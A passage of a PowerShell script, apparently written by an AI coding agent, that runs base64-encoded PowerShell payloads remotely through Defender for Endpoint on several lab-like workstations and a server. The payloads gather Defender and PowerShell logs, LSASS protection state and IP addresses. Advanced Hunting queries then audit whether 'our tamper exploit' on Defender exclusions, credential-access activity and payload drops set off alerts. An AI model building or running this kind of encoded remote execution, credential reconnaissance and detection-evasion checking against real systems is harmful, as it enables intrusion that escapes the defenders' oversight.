    $newProc = $xml.Event.EventData.Data | Where-Object { $_.Name -eq 'NewProcessName' } | Select-Object -ExpandProperty '#text'
    $cmdLine = $xml.Event.EventData.Data | Where-Object { $_.Name -eq 'CommandLine' } | Select-Object -ExpandProperty '#text'
    $cmdShort = if ($cmdLine.Length -gt 80) { $cmdLine.Substring(0,80) } else { $cmdLine }
    Write-Output "  4688: $newProc CMD=$cmdShort"
}

# PowerShell ScriptBlock log
$psBlock = Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational'; Id=4104} -MaxEvents 10 -ErrorAction SilentlyContinue
Write-Output "PS_SCRIPTBLOCK=$($psBlock.Count)"
foreach ($e in ($psBlock | Select-Object -First 3)) {
    $body = $e.Properties[2].Value
    $bodyShort = if ($body.Length -gt 100) { $body.Substring(0,100) } else { $body }
    Write-Output "  4104: $($e.TimeCreated.ToString('HH:mm:ss')) $bodyShort"
}

# SENSE/SenseIR logs
$sense = Get-WinEvent -LogName "Microsoft-Windows-SENSE/Operational" -MaxEvents 10 -ErrorAction SilentlyContinue
Write-Output "SENSE_EVENTS=$($sense.Count)"
foreach ($e in ($sense | Select-Object -First 5)) {
    $msgShort = if ($e.Message.Length -gt 100) { $e.Message.Substring(0,100) } else { $e.Message }
    Write-Output "  SENSE: ID=$($e.Id) $($e.TimeCreated.ToString('HH:mm:ss')) $msgShort"
}

# Log sizes
foreach ($logName in @('Security','Microsoft-Windows-Windows Defender/Operational','Microsoft-Windows-PowerShell/Operational','Microsoft-Windows-SENSE/Operational','Microsoft-Windows-SenseIR/Operational')) {
    try {
        $log = Get-WinEvent -ListLog $logName -ErrorAction Stop
        Write-Output "LOG_SIZE: $($log.LogName)=$($log.FileSize)B records=$($log.RecordCount)"
    } catch {}
}

Write-Output "=== DEF_LOGS_DONE ==="
'@

$deflogs_b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($deflogs_payload))

# Run on ws2
Run-Test "DEF_LOGS_WS2" $ws2 "st3_b64exec.ps1" $deflogs_b64 "iter11_deflogs_ws2"
Start-Sleep -Seconds 8

# Run on ws4
Run-Test "DEF_LOGS_WS4" $ws4 "st3_b64exec.ps1" $deflogs_b64 "iter11_deflogs_ws4"
Start-Sleep -Seconds 8

# ============================================================
# PHASE 8: ADVANCED HUNTING — FULL OPSEC AUDIT
# ============================================================
Write-Output "`n=== PHASE 8: ADVANCED HUNTING ==="

# All alerts in last 24h with full detail
Run-AH "AH_ALL_ALERTS" "DeviceAlertEvents | where Timestamp > ago(24h) | summarize AlertCount=count() by DeviceName, Title, Severity, Category | order by AlertCount desc | take 30"

# Our iter11 activities specifically
Run-AH "AH_ITER11_PROCS" "DeviceProcessEvents | where Timestamp > ago(30m) and InitiatingProcessFileName =~ 'senseir.exe' | summarize n=count() by DeviceName, FileName, ProcessCommandLine | order by n desc | take 20"

# Exclusion registry events (our tamper exploit)
Run-AH "AH_EXCL_REG" "DeviceRegistryEvents | where Timestamp > ago(2h) and RegistryKey has 'Exclusions' | project Timestamp, DeviceName, ActionType, RegistryKey, RegistryValueName | order by Timestamp desc | take 20"

# AMSI events
Run-AH "AH_AMSI" "DeviceEvents | where Timestamp > ago(2h) and ActionType has_any('Amsi','AmsiDetection','ScriptContent') | summarize n=count() by DeviceName, ActionType | order by n desc"

# Detection events
Run-AH "AH_DETECTIONS" "DeviceEvents | where Timestamp > ago(1h) and ActionType has_any('Detection','AntiMalware','Antivirus','Alert') and DeviceName has_any('ws1','ws2','ws3','ws4','fs1') | summarize n=count() by DeviceName, ActionType"

# File events (EICAR, payload drops)
Run-AH "AH_FILE_EVENTS" "DeviceFileEvents | where Timestamp > ago(1h) and DeviceName has_any('ws2','ws4') and (FileName has 'eicar' or FileName has 'payload' or FileName has 'avtest') | project Timestamp, DeviceName, ActionType, FileName, FolderPath | take 20"

# Credential access technique events
Run-AH "AH_CRED_EVENTS" "DeviceEvents | where Timestamp > ago(1h) and DeviceName has_any('ws2','ws3','ws4') and ActionType has_any('ReadProcessMemory','NtAllocateVirtualMemory','OpenProcess') | summarize n=count() by DeviceName, ActionType | order by n desc"

# Process tree from SenseIR
Run-AH "AH_PROC_TREE" "DeviceProcessEvents | where Timestamp > ago(30m) and InitiatingProcessParentFileName =~ 'mssense.exe' | project Timestamp, DeviceName, InitiatingProcessFileName, FileName, ProcessCommandLine | order by Timestamp desc | take 15"

# ============================================================
# PHASE 9: CROSS-MACHINE VERIFICATION (ws1 + fs1)
# ws1 = Win10 often unresponsive, fs1 = Server2022 slow
# Try smaller payloads with longer timeouts
# ============================================================
Write-Output "`n=== PHASE 9: CROSS-MACHINE ==="

$cross_payload = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== CROSS ==="
Write-Output "HOST=$env:COMPUTERNAME"
Write-Output "USER=$(whoami)"
Write-Output "PID=$PID"
Write-Output "OS=$([System.Environment]::OSVersion.VersionString)"

# Quick Defender state
$s = Get-MpComputerStatus -ErrorAction SilentlyContinue
Write-Output "RT=$($s.RealTimeProtectionEnabled) BM=$($s.BehaviorMonitorEnabled)"

# LSASS PPL quick check
$lsass = Get-Process lsass -ErrorAction SilentlyContinue
$ppl = Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa" -Name RunAsPPL -ErrorAction SilentlyContinue
Write-Output "LSASS_PID=$($lsass.Id) PPL=$($ppl.RunAsPPL)"

# Defender logs count
$defEvts = (Get-WinEvent -LogName "Microsoft-Windows-Windows Defender/Operational" -MaxEvents 100 -ErrorAction SilentlyContinue).Count
Write-Output "DEF_EVENTS=$defEvts"

# Network
$ips = (Get-NetIPAddress -AddressFamily IPv4 -ErrorAction SilentlyContinue | Where-Object { $_.IPAddress -ne '127.0.0.1' }).IPAddress -join ','
Write-Output "IPS=$ips"

Write-Output "=== CROSS_DONE ==="
'@

$cross_b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($cross_payload))

# ws1 (often unresponsive)
Run-Test "CROSS_WS1" $ws1 "st3_b64exec.ps1" $cross_b64 "iter11_cross_ws1" 180
Start-Sleep -Seconds 8

# fs1 (Server2022, tends to timeout)
Run-Test "CROSS_FS1" $fs1 "st3_b64exec.ps1" $cross_b64 "iter11_cross_fs1" 240

# ============================================================
# SAVE RESULTS
# ============================================================
Write-Output "`n=== SAVING RESULTS ==="
$elapsed = ((Get-Date) - $startTime).TotalMinutes
$passed = ($results.Values | Where-Object { $_.Status -eq 'SUCCESS' }).Count
$total = $results.Count
$failed = $total - $passed

Write-Output "Total time: $([math]::Round($elapsed,1)) minutes"
Write-Output "Total tests: $total"
Write-Output "PASSED: $passed  FAILED: $failed  ($([math]::Round($passed/$total*100))%)"

foreach ($k in ($results.Keys | Sort-Object)) {
    $v = $results[$k]
    $outLen = if ($v.Output) { $v.Output.Length } else { 0 }
    Write-Output "  $k = $($v.Status) (${outLen}B)"
}

$results | ConvertTo-Json -Depth 3 | Out-File -FilePath "C:\Users\akefa\.claude\plans\iter11_results.txt" -Encoding Unicode
Write-Output "Results saved to iter11_results.txt"

Write-Output "`n=== ITER11 COMPLETE ==="
